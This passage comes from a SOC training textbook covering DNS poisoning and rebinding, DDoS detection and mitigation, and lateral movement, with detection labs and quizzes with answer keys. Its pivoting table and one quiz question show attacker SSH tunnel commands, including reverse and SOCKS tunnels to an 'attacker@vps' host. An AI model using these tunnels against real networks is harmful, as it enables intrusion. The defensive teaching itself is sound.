- Analyze **DNS Reflection/Amplification** (`spoofed src IP` + open resolvers + large `ANY`/`TXT`/`DNSSEC` responses).
- Contrast **Blind vs Non-Blind IP Spoofing** (TCP handshake barrier vs UDP/ICMP stateless spoofing).
- Deploy **BCP 38 / BCP 84 ingress/egress filtering** and distinguish **Strict uRPF**, **Feasible-Path uRPF**, and **Loose uRPF**.

Prerequisites: Chapters 22 (DNS Basics) and 60 (Wireshark/tshark).

---

## 66.1 DNS Cache Poisoning, Rebinding & Fast-Flux Domains (P4-062 to P4-064)

### DNS Spoofing & Cache Poisoning
When a recursive resolver asks an authoritative server for `bank.com`, an off-path attacker races to send a forged UDP DNS reply first. If the forged answer matches the **16-bit Transaction ID (`TXID`)**, **destination UDP port**, and **question name**, the resolver caches the poisoned `A` / `NS` record—redirecting **every user** behind that resolver to malware!
- **Defenses against Cache Poisoning:**
  1. **Source Port Randomization:** Adds ~16 bits of entropy alongside the 16-bit TXID (`~4 billion` combinations instead of `65,536`).
  2. **Bailiwick Checking:** Resolvers discard out-of-zone "Additional/Glue" records (e.g., an answer from `evil.com`'s NS trying to overwrite `google.com`'s `A` record!).
  3. **DNSSEC (`RRSIG`/`DNSKEY`):** Cryptographically signs DNS records so forged answers fail validation (`SERVFAIL`).

### DNS Rebinding, Lookalike & Fast-Flux Abuse (SOC Detection Clues)
- **DNS Rebinding:** Attackers register `rebind.evil.com` with `TTL = 1s`. On first fetch, it resolves to `198.51.100.5` (serving malicious JS). One second later, the DNS entry flips to **`127.0.0.1` or `169.254.169.254`**, tricking the browser/backend into attacking localhost admin panels or cloud metadata while bypassing Same-Origin Policy!
  - *Defense:* Drop DNS responses resolving public domain names to RFC 1918/loopback/link-local IPs (**DNS Rebinding Protection** on recursive resolvers) + enforce `Host` header validation.
- **Typosquatting & IDN Homograph Attacks:** `rnicrosoft.com` or Unicode lookalike `xn--...` Punycode domains in phishing/DNS logs.
- **Fast-Flux DNS:** Botnets rotate dozens of compromised bot IPs inside `A` records with very short TTLs (e.g., `60–180s`) every few minutes to stay ahead of static IP blocklists.

> **SAMJHO (Hinglish)**
> DNS Rebinding ek smart bypass hai: attacker pehle apne domain par `TTL=1s` ke saath public IP deta hai, aur 1 second baad wahi domain **`127.0.0.1` ya `169.254.169.254`** par resolve hone lagta hai — jisse local admin panel ya cloud metadata par attack hota hai! Aur DNS Cache Poisoning rokne ke liye 3 cheezein kaam aati hain: **Source Port Randomization + Bailiwick Check + DNSSEC!**

---

## 66.2 DNS Amplification & IP Spoofing Mechanics (P4-065, P4-068, P4-069)

### Why IP Spoofing Works on UDP/ICMP (and Fails Blindly on TCP)
- **Stateless UDP/ICMP Spoofing:** An attacker crafts raw packets putting Victim's IP (`203.0.113.5`) as the `Source IP` and fires small `60-byte` DNS `TXT`/`ANY`/`DNSKEY` queries to thousands of **open recursive resolvers**. Resolvers blast `3,000+ byte` replies (`50x amplification`) straight at Victim (`203.0.113.5`)!
- **TCP Handshake Barrier (Blind Spoofing):** If an off-path attacker spoofs Victim's IP in a TCP `SYN`, the server sends `SYN-ACK` back to the *real* Victim—the blind attacker never sees the server's random **Initial Sequence Number (`ISN`)** and cannot complete the 3-way handshake! (Only **on-path / non-blind** attackers can sniff the `SYN-ACK` ISN.)

---

## 66.3 Anti-Spoofing Controls: BCP 38 and uRPF (P4-070, P4-071)

| Control | How It Stops Spoofing | Caveat for Enterprise Routing |
| :--- | :--- | :--- |
| **BCP 38 / BCP 84** | Edge router ACLs permit outbound packets ONLY if `src_ip` belongs to the customer's assigned prefix (and block **bogon / RFC 1918** inbound from WAN) | Must be deployed at ISP/enterprise edge to stop reflection attacks at source |
| **Strict uRPF** | Router checks FIB: incoming packet's `src_ip` must point back out the **exact same interface** it arrived on | **Breaks Asymmetric Routing!** Drop risk on multi-homed BGP edges |
| **Feasible-Path uRPF** | Allows `src_ip` if *any* valid BGP route exists back through that interface | Handles multi-homed asymmetry better |
| **Loose uRPF** | Only checks whether `src_ip` exists *anywhere* in the routing table (drops unroutable bogons) | Good for internet cores; does not catch valid spoofed public IPs |

> **SECURITY LINK — Investigation Caveat (`Spoofed Log Source`):**
> Never assume the `Source IP` inside a **stateless UDP log** (like raw syslog UDP 514, NTP, or single-packet DNS floods) proves true attacker attribution! UDP source IPs can be trivially forged unless validated by a completed TCP handshake, mTLS, or upstream ingress filters.

---

## Lab 66.1: Detect DNS Amplification, Rebinding & Spoofed-Source Bogons

```bash
# 1. Detect suspicious public domains resolving to private/loopback/metadata IPs (DNS Rebinding!)
tshark -r dns_ir.pcap -Y "dns.a && (dns.a == 127.0.0.1 || dns.a == 169.254.169.254 || dns.a matches \"^(10\\.|192\\.168\\.|172\\.(1[6-9]|2[0-9]|3[01])\\.)\")" \
  -T fields -e dns.qry.name -e dns.a

# 2. Detect DNS Amplification indicators (large DNS UDP responses > 512 bytes / ANY queries)
tshark -r ddos.pcap -Y "dns && udp.length > 512" -T fields -e ip.src -e ip.dst -e dns.qry.name -e dns.qry.type -e udp.length | sort -k5 -nr | head -n 20

# 3. Hunt Punycode homograph phishing domains (xn--)
tshark -r dns_ir.pcap -Y "dns.qry.name contains \"xn--\"" -T fields -e ip.src -e dns.qry.name | sort -u
```

---

## Common Mistakes

1. Enabling **Strict uRPF** on dual-ISP multi-homed routers where asymmetric routing occurs — dropping legitimate customer traffic!
2. Leaving internal recursive DNS resolvers open to the internet (`open resolver`), turning your company into a DDoS reflection weapon.
3. Attributing an attack to a `src_ip` seen in stateless UDP flood logs without verifying whether the source IP was spoofed.

---

## Chapter 66 Summary

- **Source port + TXID randomization**, **bailiwick checking**, and **DNSSEC** defend resolvers against cache poisoning.
- **DNS Rebinding** flips public domains (`TTL ~1s`) into `127.0.0.1` / `169.254.169.254`; Fast-Flux rapidly rotates botnet IPs.
- Blind TCP spoofing fails because of the randomized 3-way handshake `ISN`, whereas stateless UDP enables 50x reflection/amplification unless stopped by **BCP 38**, **Strict/Feasible/Loose uRPF**, and Response Rate Limiting (RRL).

> **SAMJHO (Hinglish)**
> Interview mein uRPF aur Spoofing ke 3 points pakke rakho: (1) Blind IP spoofing TCP par fail hota hai kyunki attacker random `SYN-ACK` sequence number dekh nahi sakta, par UDP par aasani se ho jaata hai (DNS/NTP amplification); (2) **Strict uRPF** asymmetric routing par legitimate traffic drop kar deta hai (multi-homed par **Loose/Feasible-Path** use hota hai); aur (3) Public domain ka answer `127.0.0.1` ya `169.254.169.254` aaye to **DNS Rebinding** attack hai!

---

## Chapter 66 Questions

### Section A: Multiple Choice
1. A web app fetches a URL whose domain `test.evil.org` first resolves to `198.51.100.2` (`TTL=1`) and one second later resolves to `169.254.169.254`. What attack is occurring?
   A. Fast-Flux DDoS
   B. **DNS Rebinding** (bypassing allowlist/SOP to hit internal metadata)
   C. TCP SYN flood
   D. BGP route leak
2. Why is **Strict uRPF** unsafe to enable on a dual-ISP edge router experiencing asymmetric routing?
   A. It converts UDP into TCP
   B. It drops legitimate packets arriving on Interface B whenever the router's active best route back to that source points out Interface A
   C. It disables DNSSEC
   D. It opens port 53 to the internet
3. Why can an off-path attacker NOT easily complete a spoofed TCP connection?
   A. TCP encrypts all IP headers
   B. The attacker cannot observe the server's random Initial Sequence Number (`ISN`) sent in `SYN-ACK` back to the real spoofed IP
   C. Switches block TCP SYN packets
   D. TCP uses 64-bit IP addresses

### Section B: Short Answer
1. Name three controls that harden recursive DNS resolvers against Cache Poisoning.
2. What is an **Open Recursive Resolver** and why do attackers abuse it during DDoS attacks?

### Section C: Scenario
1. Your firewall alerts on inbound `RFC 1918` (`10.5.0.0/16`) packets arriving directly on the external WAN ISP interface (`eth0`). What control is missing, and how do you mitigate it?

### Section D: Practical
1. Write a `tshark` filter to catch Punycode (`xn--`) domains and unusually large UDP DNS responses (`> 512` bytes) in `capture.pcap`.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Source port randomization + TXID randomization, strict bailiwick checking, and DNSSEC validation. (2) A resolver answering recursive queries from arbitrary external internet IPs; attackers send small spoofed-source queries to bounce 20–50x larger replies at a victim.
- **Section C:** Missing **BCP 38 / bogon ingress filtering** on WAN edge (plus ISP egress filtering). Configure an inbound WAN ACL dropping all RFC 1918, loopback (`127.0.0.0/8`), link-local (`169.254.0.0/16`), and CGNAT (`100.64.0.0/10`) source addresses arriving from the internet, and enable appropriate uRPF.
- **Section D:** `tshark -r capture.pcap -Y "dns && (dns.qry.name contains \"xn--\" || udp.length > 512)"`

---

# Chapter 67: DoS and DDoS Attacks, Detection Baselines and Mitigation

Module 82  |  Index topics P4-072 to P4-081

### Chapter Overview

Availability attacks range from raw multi-gigabit **Volumetric UDP floods** to surgical **Application-Layer (L7) Slowloris / API exhaustion** that crash a server with minimal bandwidth. Sometimes attackers launch noisy DDoS floods as a **smokescreen** to blind SOC analysts while stealing data quietly! Distinguishing volumetric, protocol-state, and application-layer DoS—and choosing the right mitigation (**SYN cookies**, **RTBH**, **BGP FlowSpec**, **CDN/WAF rate-limiting**) without breaking production—is an essential L2 SOC & IR skill.

After this chapter you will be able to:

- Classify attacks across **Volumetric** (`Gbps`/`pps`), **Protocol/State Exhaustion** (`SYN/ACK` floods, NAT/LB table exhaustion), and **Application-Layer** (`HTTP flood`, `Slowloris`, `Slow POST`, `TLS handshake exhaustion`, `ReDoS`).
- Identify classic reflection amplifiers (**DNS, NTP `monlist`, SSDP `1900`, CLDAP `389`, Memcached `11211`**) and multi-vector / pulse-wave / carpet-bombing botnet patterns.
- Spot DDoS anomalies via NetFlow/telemetry baselines (`pps` spikes, `SYN-to-ACK` ratios, `5xx` error spikes, flash-crowd comparison).
- Contrast network-level mitigations (**ACLs, SYN cookies, RTBH, BGP FlowSpec, Scrubbing centers**) with edge L7 controls (**CDN Origin Shielding, WAF rate rules, challenge-response**).
- Execute DDoS Incident Response (protecting origin IPs, preserving flow telemetry, escalating to ISP/scrubbing provider, checking for hidden intrusion smokescreens).

Prerequisites: Chapters 15 (TCP States), 49 (CDN Shielding), and 66 (Amplification & BCP 38).

---

## 67.1 The Three DDoS Classes (Volumetric vs State vs L7) (P4-072 to P4-076)

| Category | Measured In | Common Attack Vectors | What Breaks First? |
| :--- | :--- | :--- | :--- |
| **Volumetric (L3/L4)** | **`Gbps` / `Mpps`** | UDP/ICMP floods; **Reflection/Amplification** (`DNS`, `NTP 123`, `SSDP 1900`, `CLDAP 389`, `Memcached 11211`) | ISP transit pipe saturates before packets even hit your server! |
| **Protocol / State Exhaustion (L3/L4)** | **Connections/sec** | **TCP SYN Flood**, `ACK` flood, fragmented packet flood, firewall/NAT/LB state-table exhaustion | Firewall/Load Balancer runs out of connection-tracking RAM (`SYN_RECV` backlog full) |
| **Application-Layer (L7)** | **Requests/sec (RPS)** or **Open Sockets** | **HTTP Flood**, cache-bypass `?rand=`, **Slowloris** (incomplete headers), **Slow POST**, **TLS renegotiation**, **ReDoS**, HTTP/2 Rapid Reset | Web workers (`nginx`/`apache`), CPU (`TLS`), or Backend DB crash while link bandwidth looks normal! |

> **SECURITY LINK — Carpet Bombing & Smokescreen DDoS:**
> Modern botnets use **Carpet Bombing** (sending modest Mbps across thousands of `/24` IPs so no single IP trips per-host volumetric thresholds) and **Pulse-Wave** bursts (alternating 10-minute floods to exhaust incident teams). Even worse, ransomware/APT groups sometimes trigger small L7/DDoS noise to distract L1 SOC analysts while pivoting silently inside AD!

---

## 67.2 Detection Baselines & Legitimate Flash Crowds (P4-077)

How do you distinguish an attack from a legitimate marketing flash crowd (e.g., ticket sale launch)?

| Signal | Legitimate Flash Crowd | DDoS Attack |
| :--- | :--- | :--- |
| **`SYN` vs `ACK` Ratio** | Balanced `~1:1` (`SYN` completes full handshake & HTTP fetch) | Extreme imbalance (`1000:1` `SYN` without final `ACK`) |
| **Request Diversity & Assets** | Loads full page + CSS/JS/images + valid cookies/referrers | Hits one expensive `/search` or `/login` endpoint repeatedly with zero static assets |
| **Geographic / ASN Spread** | Matches target business regions | Unexpected surge from residential IoT botnet ASNs or single cloud VPS ranges |
| **User-Agent & TLS JA3** | Modern browser variety | Single outdated UA or anomalous JA3 fingerprint across thousands of IPs |

```bash
# Quick NetFlow/PCAP triage for TCP SYN flood & Slowloris indicators
# 1. Ratio of SYN-only packets vs SYN-ACK vs RST in PCAP
tshark -r ddos.pcap -Y "tcp.flags.syn==1 && tcp.flags.ack==0" | wc -l
tshark -r ddos.pcap -Y "tcp.flags.syn==1 && tcp.flags.ack==1" | wc -l

# 2. Detect Slowloris / many half-complete HTTP connections on Linux web server
ss -tan 'sport = :443 or sport = :80' | awk '{print $1}' | sort | uniq -c | sort -nr
```

---

## 67.3 Mitigation Architecture & DDoS IR Playbook (P4-078 to P4-081)

You **cannot** mitigate a `50 Gbps` volumetric flood on a `1 Gbps` firewall sitting inside your office—your upstream ISP pipe is already saturated! Mitigation must match the layer:

| Control | Layer | How It Works & Trade-Off |
| :--- | :--- | :--- |
| **SYN Cookies (`tcp_syncookies=1`)** | Host / LB | Encodes handshake state cryptographically in initial `ISN` without allocating RAM until client sends final `ACK`! |
| **RTBH (Remotely Triggered Black Hole)** | ISP / BGP | Uses BGP blackhole community (`65535:666`) to tell ISPs to drop **all** traffic to the victim IP — saves other customers, **takes victim IP offline** |
| **BGP FlowSpec** | ISP / Core | Pushes granular ACLs via BGP (e.g., drop ONLY `UDP src-port 11211` or `proto 17` to victim IP) — keeps port 443 web alive! |
| **Scrubbing Center & Anycast CDN** | Upstream Cloud | Diverts BGP `/24` prefixes through massive cleaning centers that drop bad packets and forward clean traffic via GRE/tunnel |
| **Edge WAF / Origin Shielding** | L7 Edge | Blocks bad bots via JS challenges, aggressive rate-limits, and firewalling direct origin IPs so attackers can't bypass CDN! |

> **SAMJHO (Hinglish)**
> DDoS ka sabse important architectural rule: Agar tumhara office link `1 Gbps` ka hai aur `50 Gbps` UDP flood aa raha hai, to tumhara local firewall **kuch nahi kar sakta** kyunki pipe bahar se hi jam ho chuki hai! Isliye volumetric DDoS **upstream ISP (BGP FlowSpec / RTBH / Scrubbing Center)** par rukta hai; State flood **SYN Cookies** se rukta hai; aur L7 flood **CDN + WAF rate-limiting + Origin Shielding** se rukta hai!

---

## Lab 67.1: Triage SYN Flood vs Slowloris vs Amplification Signals

```bash
# 1. Inspect Linux SYN backlog & SYN cookies status
sysctl net.ipv4.tcp_max_syn_backlog net.ipv4.tcp_syncookies net.netfilter.nf_conntrack_count net.netfilter.nf_conntrack_max 2>/dev/null

# 2. Top source ports in UDP reflection flood (spot 123 NTP, 53 DNS, 1900 SSDP, 389 CLDAP, 11211 Memcached)
tshark -r ddos.pcap -Y "udp" -T fields -e udp.srcport | sort | uniq -c | sort -nr | head -n 10

# 3. Top IPs holding connections against web server right now (spot Slowloris / single-IP L7 flood)
ss -nt state established '( sport = :80 or sport = :443 )' | awk 'NR>1 {split($5,a,":"); print a[1]}' | sort | uniq -c | sort -nr | head -n 15
```

---

## Common Mistakes

1. Leaving the origin server's public IP reachable directly from `0.0.0.0/0` behind a CDN — attackers bypass Cloudflare/Akamai and flatten the origin directly!
2. Using **RTBH (Black Hole)** blindly without realizing it drops **100% of traffic** to that IP (completing the attacker's outage goal for that service while saving neighboring IPs); use **BGP FlowSpec** or scrubbing when surgical port filtering is needed.
3. Closing a DDoS incident without checking EDR/SIEM for stealth intrusion/lateral movement triggered behind the noisy flood.

---

## Chapter 67 Summary

- DDoS divides into **Volumetric** (`Gbps/pps`, DNS/NTP/CLDAP/Memcached reflection), **Protocol/State** (`SYN` flood / conntrack exhaustion), and **Application L7** (`Slowloris`, cache-busting HTTP floods, `ReDoS`).
- Compare `SYN:ACK` ratios, static-asset fetching, ASN spread, and JA3 fingerprints to separate true attacks from legitimate flash crowds.
- Apply **SYN Cookies** for SYN floods, **BGP FlowSpec / Scrubbing** (vs last-resort **RTBH**) upstream for volumetric floods, and **CDN Origin Shielding + WAF challenges** for L7 attacks.

> **SAMJHO (Hinglish)**
> DDoS ke 3 flavours aur unke exact fixes rat lo:
> - **Volumetric (pipe full):** Upstream Scrubbing / BGP FlowSpec (RTBH sirf aakhiri option kyunki wo target IP ko totally blackhole kar deta hai!).
> - **State Exhaustion (SYN flood):** `tcp_syncookies = 1` + connection timeouts kam karna.
> - **L7 App Flood (Slowloris / `/login` flood):** WAF rate limit, JS challenge, cache tuning, aur **Origin IP shielding**!

---

## Chapter 67 Questions

### Section A: Multiple Choice
1. How do **TCP SYN cookies** prevent a server from crashing during a massive SYN flood?
   A. They block all inbound port 443 connections
   B. They encode connection parameters cryptographically inside the server's `SYN-ACK` sequence number (`ISN`) without allocating `SYN_RECV` memory until the final `ACK` returns
   C. They switch TCP to UDP
   D. They trigger RTBH automatically
2. Which mitigation stops a `40 Gbps` UDP Memcached (`src port 11211`) reflection flood *upstream at the ISP* while keeping TCP 443 web traffic flowing to the victim IP?
   A. Increasing local server RAM
   B. **BGP FlowSpec** rule filtering `UDP src-port 11211` toward the victim prefix
   C. Local `ufw deny 11211` on the web server
   D. RTBH blackholing the victim IP
3. A botnet sends incomplete HTTP headers slowly (`1 header line every 10 seconds`) over 5,000 open sockets using less than 2 Mbps total bandwidth, starving web workers. What attack is this?
   A. Memcached amplification
   B. **Slowloris** (Application-Layer State Exhaustion)
   C. Carpet bombing
   D. ARP poisoning

### Section B: Short Answer
1. Why does **Origin IP Shielding** matter so much when mitigating L7 DDoS via a CDN?
2. List two behavioral differences between a legitimate flash crowd and an automated L7 HTTP flood.

### Section C: Scenario
1. Your external DNS/web link (`1 Gbps`) is pegged at `99%` inbound utilization with `UDP source port 389` (CLDAP) packets. Your junior analyst suggests adding a `DROP udp src-port 389` rule on the office perimeter firewall. Will this restore internet service? Why or why not?

### Section D: Practical
1. Write a Linux `ss` + `awk` command to find the top 10 client IPs holding the highest number of `ESTABLISHED` connections against local TCP port `443`.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) If the origin server's direct IP responds to `0.0.0.0/0`, attackers look up historical DNS/SSL records and flood the origin directly, bypassing CDN WAF and rate-limiting completely. (2) Flash crowds fetch normal static assets (CSS/JS/images), show diverse modern browser fingerprints/cookies, and complete balanced TCP handshakes; botnets hammer expensive dynamic endpoints with abnormal User-Agents/JA3s and zero static asset loads.
- **Section C:** **No!** By the time packets reach the office perimeter firewall, the `1 Gbps` ISP circuit is already 100% saturated upstream. Mitigation must happen upstream via the ISP (**BGP FlowSpec** dropping `UDP/389` or **Scrubbing Center**).
- **Section D:** `ss -nt state established 'sport = :443' | awk 'NR>1 {split($5,a,":"); print a[1]}' | sort | uniq -c | sort -nr | head -n 10`

---

# Chapter 68: Lateral Movement and Pivoting Detection and Containment

Module 83  |  Index topics P4-082 to P4-091

### Chapter Overview

Initial compromise on one phishing-victim laptop rarely gives an attacker the crown jewels. Attackers escalate privileges locally, harvest passwords/hashes/Kerberos tickets, discover internal hosts (`SMB`, `LDAP`, `ARP`), and **move laterally** across the network via legitimate admin protocols (**SMB/ADMIN$**, **WMI**, **WinRM**, **RDP**, **SSH**) or **pivot** through dual-homed jump hosts using **SOCKS proxies and SSH tunnels**. Catching **East-West** lateral movement before domain-wide ransomware encryption is the defining test of a Tier-2 SOC Analyst.

After this chapter you will be able to:

- Trace the internal lateral-movement workflow: initial foothold -> internal discovery (`ARP`/`LDAP`/`SMB`) -> credential abuse -> remote execution -> pivoting.
- Identify network & endpoint footprints of **Pass-the-Hash**, **Pass-the-Ticket**, **NTLM Relay**, and **SSH key reuse**.
- Differentiate remote administration channels used maliciously: **SMB (`445`)**, **RPC/WMI (`135` + dynamic)**, **WinRM (`5985/5986`)**, **RDP (`3389`)**, **PsExec service creation**, Scheduled Tasks, and **Linux SSH fan-out (`22`)**.
- Explain **Pivoting & Tunneling** (`ssh -L`, `ssh -R`, **Dynamic SOCKS5 `ssh -D`**, `chisel` / reverse proxies, dual-homed hosts).
- Detect lateral movement in SIEM/Zeek/Windows logs and execute rapid containment without destroying forensic timelines.

Prerequisites: Chapters 27–28 (SSH/RDP/SMB), 53 (Cloud/Subnet Isolation), and 64 (Horizontal Scans).

---

## 68.1 Credential Abuse & Remote Admin Channels (P4-082 to P4-085)

| Remote Method | Ports / Protocols | Windows / Linux Log Footprint | Malicious Anomaly Indicator |
| :--- | :--- | :--- | :--- |
| **PsExec / SMB Admin Share** | **TCP `445`** (`ADMIN$`, `IPC$`, `C$`) | Win **`5140`/`5145`** (share access) + **`7045`/`4697`** (`PSEXESVC` / random 8-char service created) | Workstation-to-Workstation `ADMIN$` access (users should NOT talk to each other over SMB!) |
| **WMI (`wmic` / `Impacket wmiexec`)** | **TCP `135`** + dynamic RPC `49152–65535` | `WmiPrvSE.exe` spawning `cmd.exe` / `powershell.exe` (**Sysmon Event ID 1**) | Parent process `WmiPrvSE.exe` launching encoded PowerShell! |
| **WinRM / PowerShell Remoting** | **TCP `5985`** (HTTP) / **`5986`** (HTTPS) | `wsmprovhost.exe` spawning shell; WinRM Operational `91` | Helpdesk/non-admin workstation initiating WinRM to servers |
| **RDP (`3389`)** | **TCP/UDP `3389`** | Win **`4624` Logon Type `10`** (or Type `3` NLA) + `TerminalServices` `1149` | Off-hours RDP from compromised internal laptop to Domain Controller / jumpbox |
| **SSH Fan-Out (Linux)** | **TCP `22`** | `/var/log/auth.log` `Accepted publickey` / `password` | Compromised web/build box SSHing rapidly to 15+ internal DB/app hosts |

### Credential Attacks on the Wire
- **Pass-the-Hash (PtH):** Uses stolen NTLM hash directly over SMB/WMI/WinRM without knowing the plaintext password -> produces **`Logon Type 3`** with **`NTLM` authentication (`4624`)** instead of normal domain Kerberos!
- **Pass-the-Ticket (PtT) / Overpass-the-Hash:** Injects forged/stolen Kerberos TGT/TGS (`Kerberos 4768/4769` with unusual encryption `RC4-HMAC 0x17` instead of `AES256`)!
- **NTLM Relay:** Attacker intercepts SMB/HTTP NTLM challenge (from LLMNR/NBT-NS/ARP poisoning) and relays it live to another server—stopped by **SMB Signing (`RequireSecuritySignature`)** and **LDAP Signing / EPA**.

> **SAMJHO (Hinglish)**
> Lateral Movement pakadne ke 4 golden rules:
> 1. **Workstation-to-Workstation SMB (`445`) ya RDP (`3389`)** normal offices mein ZERO hona chahiye — dikha matlab lateral movement!
> 2. **`WmiPrvSE.exe` ya `services.exe` se `cmd.exe`/`powershell.exe` spawn** hona WMI/PsExec execution ka saboot hai (`4688` / Sysmon `1` + `7045`).
> 3. Active Directory environment mein sudden **`NTLM` (`Logon Type 3`)** login spikes **Pass-the-Hash** ka signal hain!

---

## 68.2 Pivoting & Network Tunneling (P4-086, P4-087)

When a firewall blocks direct access from the internet (or DMZ) to an internal DB subnet, attackers compromise a **dual-homed pivot host** (like a web server with legs in DMZ + Internal VLAN) and route attack tools through it:

| Technique | Command / Mechanism | SOC Wire & Host Signal |
| :--- | :--- | :--- |
| **SSH Local Port Forward (`-L`)** | `ssh -L 3389:10.50.0.10:3389 user@pivot` | Pivot SSH daemon opens outbound connection to internal `10.50.0.10:3389` |
| **SSH Remote Reverse Tunnel (`-R`)** | `ssh -R 1080:127.0.0.1:1080 attacker@vps` | Compromised internal host maintains persistent outbound `TCP 22` (or `443`) to external VPS |
| **Dynamic SOCKS5 Proxy (`-D`)** | `ssh -D 9050 user@pivot` (or `chisel`/`ligolo-ng`) | Pivot host suddenly initiates dozens of scans (`445/3389/1433`) via `sshd` or unusual `chisel` binary! |

- **Why Flat Networks Lose:** Without VLAN segmentation, **microsegmentation**, and **Bastion / Jump Server enforcement**, a single phished HR laptop can scan and pivot straight to backup servers and Domain Controllers!

---

## 68.3 East-West Detection, Timeline & Containment (P4-088 to P4-091)

### High-Confidence Detection Signals
1. **Unusual SMB (`445`) Fan-Out:** Single internal host contacting `> 5` peers on TCP `445` inside 2 minutes.
2. **Privileged Account From Workstation:** Domain Admin (`4672`) logging onto a regular user laptop via `Logon Type 3` or `10` (exposes DA credentials in LSASS!).
3. **Process Lineage Mismatch:** `sshd` on Linux spawning `python`/`nmap`, or `svchost.exe`/`WmiPrvSE.exe` spawning `whoami`/`nltest`/`net group "Domain Admins" /domain`.

### Rapid IR Containment Checklist
1. **Host Isolate (EDR/SG):** Cut East-West access immediately while keeping EDR management channel alive.
2. **Revoke & Rotate:** Disable compromised account, revoke active Kerberos/OAuth tokens (`krbtgt` double-reset if Golden Ticket suspected), rotate local admin/SSH keys.
3. **Block Management Paths:** Enforce host firewall blocking workstation-to-workstation `445/135/3389/5985` and kill unauthorized pivot tunnels (`ss`/`Get-NetTCPConnection`).

---

## Lab 68.1: Hunt Lateral Movement in Zeek / PCAP & Windows/Linux Logs

```bash
# 1. PCAP triage: spot East-West SMB (445), WinRM (5985), WMI/RPC (135), RDP (3389) fan-out
tshark -r internal_ew.pcap -Y "tcp.flags.syn == 1 && tcp.flags.ack == 0 && (tcp.dstport==445 || tcp.dstport==5985 || tcp.dstport==3389 || tcp.dstport==135)" \
  -T fields -e frame.time_utc -e ip.src -e ip.dst -e tcp.dstport | sort -u

# 2. Windows PowerShell: hunt service creations (7045) & network logons (4624 Type 3/10)
Get-WinEvent -FilterHashtable @{LogName='System';Id=7045} -MaxEvents 15 | Select-Object TimeCreated,Message
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4624} -MaxEvents 50 |
  Where-Object {$_.Properties[8].Value -in 3,10} | Select-Object TimeCreated,@{N='IP';E={$_.Properties[18].Value}},@{N='Type';E={$_.Properties[8].Value}}
```

---

## Common Mistakes

1. Monitoring only **North-South** perimeter firewalls while leaving **East-West** workstation-to-workstation SMB/RDP/WinRM unlogged and wide open.
2. Allowing Domain Admins to RDP onto regular user workstations — giving attackers easy credential dumping (`LSASS`) for instant domain takeover!
3. Disabling a compromised user account during IR without terminating active SSH/VPN/SOCKS pivot sessions or checking newly dropped `scheduled tasks`/`services` on target servers.

---

## Chapter 68 Summary

- Attackers move laterally via **SMB (`445`)**, **WMI (`135` + RPC)**, **WinRM (`5985/5986`)**, **RDP (`3389`)**, and **SSH (`22`)**, abusing Pass-the-Hash (`Type 3 NTLM`), Pass-the-Ticket, and NTLM Relay (stopped by **SMB Signing**).
- Pivoting via **SSH `-D` / `-R` tunnels**, `chisel`, or dual-homed jump hosts turns one foothold into deep internal access.
- Detect lateral movement via East-West fan-out, `7045` service creation, `WmiPrvSE` child processes, and unusual `4624` Types 3/10; contain via host isolation, token/credential rotation, and East-West segmentation.

> **SAMJHO (Hinglish)**
> Lateral Movement + Pivoting interview mein clear bolna:
> - **Pass-the-Hash** = AD mein unexpected `Logon Type 3 + NTLM` traffic!
> - **NTLM Relay** rokne ka sabse pakka tarika = **SMB Signing enforce karna**!
> - **Pivoting** = Hacked machine par `ssh -D` / `ssh -R` ya `chisel` chalakar internal subnet scan karna — pakadne ke liye `sshd`/unknown binary ka East-West fan-out aur `SYN-SENT` spikes dekho!

---

## Chapter 68 Questions

### Section A: Multiple Choice
1. In an Active Directory network, workstation `10.10.5.14` initiates SMB (`TCP 445`) connections to 25 other employee workstations and creates a random-named service (`Event ID 7045`) on three of them. What is happening?
   A. Normal Windows Update sharing
   B. **Lateral movement** (likely PsExec/SMB service execution)
   C. DHCP renewal
   D. DNS Rebinding
2. Which control directly prevents an attacker on a LAN from relaying captured NTLM authentication challenges to another server over SMB?
   A. Disabling TLS 1.3
   B. Enforcing **SMB Signing (`RequireSecuritySignature`)**
   C. Enabling ICMP Echo
   D. Using SNMPv2c
3. An attacker compromises a DMZ Linux web server and runs `ssh -D 9050 -f -N attacker@vps` or `chisel` to route internal `nmap`/`impacket` scans from their external laptop through the web server. What is this technique called?
   A. BGP Hijacking
   B. **Dynamic SOCKS Pivoting / Tunneling**
   C. DNS Cache Poisoning
   D. Slowloris

### Section B: Short Answer
1. Explain the difference between **WinRM (`5985`)**, **WMI (`135`)**, and **PsExec (`445`)** footprints during Windows lateral movement.
2. Why should Domain Administrator accounts never log onto regular user workstations?

### Section C: Scenario
1. At 03:00 UTC, Security logs on server `FS01` record `4624` (`Logon Type 3`, Authentication Package: `NTLM`, Source IP: `10.20.4.77` a finance laptop), followed 4 seconds later by `5145` access to `ADMIN$` and `4697` service `xK9mQ2.exe` installed. Identify the probable technique and list immediate IR steps.

### Section D: Practical
1. Write a `tshark` filter to catch any workstation-to-workstation lateral movement attempts across `10.20.0.0/16` on SMB (`445`), RDP (`3389`), and WinRM (`5985/5986`).

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) PsExec copies a binary to `ADMIN$` (`445`) and creates a service (`7045`/`4697`); WMI connects via RPC `135` + high ports and spawns child processes under `WmiPrvSE.exe`; WinRM uses HTTP/HTTPS `5985/5986` and spawns execution under `wsmprovhost.exe`. (2) Logging onto a workstation caches Domain Admin NTLM hashes / Kerberos TGTs in workstation memory (`LSASS`), allowing an attacker with local admin there to dump DA credentials and compromise the whole domain.
- **Section C:** **Pass-the-Hash + Remote SMB Service Execution (PsExec-style)** from compromised laptop `10.20.4.77`. Immediate IR: (1) Network-isolate both `10.20.4.77` and `FS01` via EDR/SG; (2) Disable the abused account & revoke sessions; (3) Capture memory/triage `xK9mQ2.exe` + check other servers accessed by that account; (4) Reset compromised credentials.
- **Section D:** `tshark -r lan.pcap -Y "ip.src == 10.20.0.0/16 && ip.dst == 10.20.0.0/16 && (tcp.dstport==445 || tcp.dstport==3389 || tcp.dstport==5985 || tcp.dstport==5986)"`

---

# Chapter 69: Detecting Network-Based Attacks (IDS/IPS Fundamentals and Evasion)

Module 84  |  Index topics P4-092 to P4-101

### Chapter Overview

